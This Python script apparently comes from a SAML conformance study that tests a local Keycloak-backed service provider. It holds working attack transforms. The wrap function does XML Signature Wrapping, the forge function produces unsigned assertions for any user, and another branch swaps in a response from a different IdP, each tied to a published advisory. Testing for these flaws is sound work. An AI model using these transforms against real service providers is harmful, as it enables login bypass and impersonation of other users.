"""Browser for the SAML scenarios of the unseen test: starts the SP login, authenticates at Keycloak, takes the
SAMLResponse form that Keycloak returns and posts it to the ACS, optionally transformed, then opens /app.
Transforms (the attacker's browser):
  none            post the Response as issued (conforming)
  wrap NAME       XML Signature Wrapping (lightsaml GHSA-w553-pwx6-3mg9): the genuine signed assertion, without its
                  signature, is moved into samlp:Extensions; a copy with the same ID, the genuine signature and NameID
                  NAME is the direct child that the SP reads
  forge NAME      no IdP login: an unsigned Response with an assertion for NAME, built by the attacker (GPUStack)
  swap-idp URL    SimpleSAMLphp GHSA-q8r6-xj3f-wrrm: outside the capture, the user logs in at another trusted IdP through
                  its IdP-initiated URL (signed assertion, unsigned Response, no InResponseTo); in the captured browser
                  the SP login starts (request to the SP's IdP); the other IdP's Response, with the unsigned
                  Response/@InResponseTo set to the ID of that request, is posted to the ACS
  artifact        HTTP-Artifact binding (SAML Bindings 3.6), conforming: the SP login starts, the user authenticates at
                  Keycloak, which redirects the browser to the ACS with SAMLart; the SP resolves it in the back channel
  idp-artifact URL  HTTP-Artifact, IdP-initiated at the attacker's IdP (simplesamlphp/saml2 GHSA-6929-8p9f-26jx,
                  GHSA-r7hw-jx6r-756g): the browser opens URL, which redirects it to the ACS with that IdP's artifact
Usage: saml_browser.py [--proxy URL] --sp http://localhost:5060 --acs PATH --app PATH --transform none|wrap NAME|forge NAME"""
import base64, html, os, re, sys, urllib.parse, uuid, datetime
from xml.dom import minidom
import requests
ENV = dict(l.strip().split('=', 1) for l in open(os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..',
           'msc-drawer-conformance-keycloak', '.env')) if '=' in l and not l.startswith('#'))
a = sys.argv[1:]; s = requests.Session()
def opt(n, d=None): return a[a.index(n) + 1] if n in a else d
if '--proxy' in a: s.proxies = {'http': opt('--proxy')}
SP, ACS, APP = opt('--sp'), opt('--acs'), opt('--app')
T = a[a.index('--transform') + 1:]
P, A, DS = 'urn:oasis:names:tc:SAML:2.0:protocol', 'urn:oasis:names:tc:SAML:2.0:assertion', 'http://www.w3.org/2000/09/xmldsig#'

def follow(url, data=None, hops=10):
    for _ in range(hops):
        for c in s.cookies: c.secure = False      # browsers send Secure cookies to http://localhost (as app_flow.py)
        r = s.request('POST' if data is not None else 'GET', url, data=data, allow_redirects=False, timeout=30); data = None
        loc = r.headers.get('Location'); print(f'  {r.status_code} {urllib.parse.urlparse(url).path}')
        if not loc: return r, url
        url = urllib.parse.urljoin(url, loc)
    return r, url

def fields(body):
    return {m.group(1): html.unescape(m.group(2)) for m in re.finditer(r'<input[^>]*name="([^"]+)"[^>]*value="([^"]*)"', body, re.I)}

def wrap(xml, name):
    d = minidom.parseString(xml); resp = d.documentElement
    gen = [n for n in resp.childNodes if n.nodeType == 1 and n.namespaceURI == A and n.localName == 'Assertion'][0]
    forged = gen.cloneNode(True)
    for nid in forged.getElementsByTagNameNS(A, 'NameID'): nid.firstChild.data = name
    sig = [n for n in gen.childNodes if n.nodeType == 1 and n.namespaceURI == DS and n.localName == 'Signature'][0]
    gen.removeChild(sig)
    resp.replaceChild(forged, gen)                       # the forged copy takes the place of the genuine assertion
    ext = d.createElementNS(P, (resp.prefix + ':' if resp.prefix else '') + 'Extensions')
    ext.appendChild(gen)                                 # the genuine one, unsigned, inside samlp:Extensions
    status = [n for n in resp.childNodes if n.nodeType == 1 and n.localName == 'Status'][0]
    resp.insertBefore(ext, status)
    return d.toxml()

def forge(name, in_response_to, issuer='http://localhost:8080/realms/msc-study'):
    now = datetime.datetime.now(datetime.timezone.utc); t = now.strftime('%Y-%m-%dT%H:%M:%SZ'); na = (now + datetime.timedelta(minutes=5)).strftime('%Y-%m-%dT%H:%M:%SZ')
    irt = f' InResponseTo="{in_response_to}"' if in_response_to else ''
    return (f'<samlp:Response xmlns:samlp="{P}" xmlns:saml="{A}" ID="_{uuid.uuid4().hex}" Version="2.0" IssueInstant="{t}" Destination="{SP}{ACS}"{irt}>'
            f'<saml:Issuer>{issuer}</saml:Issuer><samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>'
            f'<saml:Assertion ID="_{uuid.uuid4().hex}" Version="2.0" IssueInstant="{t}"><saml:Issuer>{issuer}</saml:Issuer>'
            f'<saml:Subject><saml:NameID>{name}</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">'
            f'<saml:SubjectConfirmationData NotOnOrAfter="{na}" Recipient="{SP}{ACS}"{irt}/></saml:SubjectConfirmation></saml:Subject>'
            f'<saml:Conditions NotBefore="{t}" NotOnOrAfter="{na}"><saml:AudienceRestriction><saml:Audience>{opt("--audience", "")}</saml:Audience></saml:AudienceRestriction></saml:Conditions>'
            f'<saml:AuthnStatement AuthnInstant="{t}"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement>'
            f'<saml:AttributeStatement><saml:Attribute Name="email"><saml:AttributeValue>{name}</saml:AttributeValue></saml:Attribute></saml:AttributeStatement>'
            f'</saml:Assertion></samlp:Response>')

def keycloak_login(sess, url):
    r = sess.get(url, timeout=30)
    m = re.search(r'<form[^>]*id="kc-form-login"[^>]*action="([^"]*)"', r.text)
    for c in sess.cookies: c.secure = False
    r = sess.post(html.unescape(m.group(1)), data={'username': ENV['TEST_USER'], 'password': ENV['TEST_USER_PASSWORD'], 'credentialId': ''}, timeout=30)
    return fields(r.text)

if T[0] == 'swap-idp':
    other = keycloak_login(requests.Session(), T[1])               # not through the proxy
    xml = base64.b64decode(other['SAMLResponse']).decode()
    r, url = follow(SP + opt('--login', '/login.php'))
    import zlib
    req = zlib.decompress(base64.b64decode(dict(urllib.parse.parse_qsl(urllib.parse.urlparse(url).query))['SAMLRequest']), -15).decode()
    rid = re.search(r'\sID="([^"]+)"', req).group(1)
    d = minidom.parseString(xml); d.documentElement.setAttribute('InResponseTo', rid)
    print('  (Response of the other IdP bound to request', rid + ')')
    form = {'SAMLResponse': base64.b64encode(d.toxml().encode()).decode()}
elif T[0] == 'artifact':
    r, url = follow(SP + opt('--login', '/login'))
    m = re.search(r'<form[^>]*id="kc-form-login"[^>]*action="([^"]*)"', r.text)
    r, url = follow(html.unescape(m.group(1)), {'username': ENV['TEST_USER'], 'password': ENV['TEST_USER_PASSWORD'], 'credentialId': ''})
    form = fields(r.text) if 'SAMLart' in r.text else None    # artifact in an auto-submitted form (HTTP-POST), else redirected
elif T[0] == 'idp-artifact':
    r, url = follow(T[1])
    form = None
elif T[0] == 'forge':
    form = {'SAMLResponse': base64.b64encode(forge(T[1], None).encode()).decode()}
else:
    r, url = follow(SP + opt('--login', '/login'))
    m = re.search(r'<form[^>]*id="kc-form-login"[^>]*action="([^"]*)"', r.text)
    r, url = follow(html.unescape(m.group(1)), {'username': ENV['TEST_USER'], 'password': ENV['TEST_USER_PASSWORD'], 'credentialId': ''})
    form = fields(r.text)
    if T[0] == 'wrap':
        form['SAMLResponse'] = base64.b64encode(wrap(base64.b64decode(form['SAMLResponse']).decode(), T[1]).encode()).decode()
if form is not None: r, url = follow(SP + ACS, form)
# the outcome is read outside the capture (a browser opens the application only if the ACS sends it there)
o = requests.Session(); o.cookies.update(s.cookies)
for c in o.cookies: c.secure = False
app = o.get(SP + APP, timeout=30)
print('outcome:', app.status_code, APP, re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', app.text))[:100])
